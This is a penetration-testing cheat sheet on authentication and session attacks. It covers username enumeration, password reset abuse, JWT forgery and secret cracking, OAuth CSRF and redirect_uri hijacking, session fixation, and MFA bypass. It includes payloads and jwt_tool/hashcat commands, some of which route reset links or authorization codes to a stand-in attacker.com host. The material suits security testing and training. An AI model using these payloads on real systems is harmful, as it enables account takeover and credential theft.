# 🔐 Authentication & Session Vulnerabilities

## Overview

Authentication weaknesses allow attackers to compromise user accounts without knowing valid credentials. Session vulnerabilities allow hijacking authenticated sessions.

---

## Username Enumeration

```
# Different error messages
"Invalid username"  vs  "Invalid password"

# Different response times (valid user takes longer to check password)
# Different HTTP status codes
# Different response lengths

# Registration endpoint
POST /register {"email":"victim@target.com"}
→ "Email already in use" = user exists
```

---

## Password Reset Flaws

```
# Predictable token
/reset?token=12345678  (sequential / timestamp based)

# Token reuse
Use old reset token after password already changed

# Host header poisoning
Add: Host: attacker.com
→ Reset link sent to victim contains attacker.com URL

# Account takeover via email parameter manipulation
POST /reset-password {"email":"victim@target.com&email=attacker@attacker.com"}

# Password reset via response manipulation
{"status": "error"} → {"status": "success"}
```

---

## JWT (JSON Web Token) Attacks

### Decode JWT

```bash
# JWT structure: header.payload.signature (base64)
echo "eyJhbGc..." | base64 -d

# Or use jwt.io, jwt_tool
python3 jwt_tool.py TOKEN
```

### Algorithm None Attack

```python
# Change algorithm to "none", remove signature
header = base64({"alg":"none","typ":"JWT"})
payload = base64({"user":"admin","role":"admin"})
token = header + "." + payload + "."
```

### HS256 → RS256 Confusion

```bash
# If server uses RS256 but also accepts HS256:
# Sign token with RS256 public key using HS256
python3 jwt_tool.py TOKEN -X k -pk public.pem
```

### Weak Secret Brute Force

```bash
hashcat -a 0 -m 16500 TOKEN /usr/share/wordlists/rockyou.txt
python3 jwt_tool.py TOKEN -C -d wordlist.txt
```

### JWT Kid Header Injection

```json
{"alg":"HS256","kid":"../../dev/null"}
# Sign with empty string as secret
```

---

## OAuth Vulnerabilities

### Missing State Parameter (CSRF on OAuth)

```
# Craft authorization URL without state
https://target.com/oauth/authorize?client_id=X&redirect_uri=https://target.com/callback&response_type=code
# No state = CSRF possible → account takeover
```

### Open Redirect in redirect_uri

```
redirect_uri=https://target.com/redirect?url=https://attacker.com
# Authorization code sent to attacker
```

### Scope Manipulation

```
# Request more scopes than intended
scope=read+write+admin
```

---

## Session Fixation

```
# Attacker sets a known session ID before login
GET /login?PHPSESSID=KNOWN_SESSION_ID

# Victim logs in → session ID remains the same
# Attacker uses the known session ID to access victim's account
```

---

## Cookie Security Issues

```
# Missing flags
Set-Cookie: session=abc123
# Should be: Set-Cookie: session=abc123; Secure; HttpOnly; SameSite=Strict

# Predictable session IDs
session=user123_1234567890  (predictable pattern)

# Short session IDs
session=a1b2c3  (brute-forceable)
```

---

## Multi-Factor Authentication Bypass

```
# Skip MFA step by going directly to post-auth URL
# Submit invalid OTP — check if response reveals correct OTP
# Brute force OTP (if no rate limiting)
# Try previous valid OTP (if no expiry)
# Use "remember this device" cookie and remove MFA requirement
# Race condition: submit two OTPs simultaneously
```

---

## Checklist

- [ ] Test for username enumeration via error messages
- [ ] Test password reset token predictability / reuse
- [ ] Test Host Header injection on password reset
- [ ] Decode and inspect JWT tokens
- [ ] Try JWT alg:none attack
- [ ] Brute-force weak JWT secrets with hashcat
- [ ] Check OAuth state parameter existence
- [ ] Check `redirect_uri` for open redirect
- [ ] Test session fixation
- [ ] Check cookie flags (Secure, HttpOnly, SameSite)
- [ ] Test MFA bypass (skip, brute-force, replay)

---

## References

- [PortSwigger Authentication Labs](https://portswigger.net/web-security/authentication)
- [jwt_tool](https://github.com/ticarpi/jwt_tool)
- [PayloadsAllTheThings - Authentication Bypass](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Authentication%20Bypass)
